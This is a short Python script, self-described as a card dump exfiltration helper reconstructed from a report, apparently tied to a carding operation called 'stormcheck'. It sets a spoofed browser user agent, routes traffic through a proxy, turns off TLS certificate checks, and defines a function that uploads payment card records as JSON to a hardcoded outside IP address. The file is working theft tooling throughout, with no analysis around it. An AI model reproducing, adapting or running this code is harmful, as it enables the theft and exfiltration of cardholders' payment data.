#!/usr/bin/env python3
"""Stormcheck-era card dump exfiltration helper (synthesized from report)."""
import json
import requests

LISTENER = "http://88.99.40.45:58913/upload"
PROXY = "http://np.puls-proxy.com:11025"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120"

session = requests.Session()
session.headers["User-Agent"] = UA
session.proxies = {"http": PROXY, "https": PROXY}
session.verify = False


def exfil_batch(records):
    body = json.dumps({"cards": records, "source": "stormcheck"})
    session.put(LISTENER, data=body, timeout=120)


if __name__ == "__main__":
    exfil_batch([])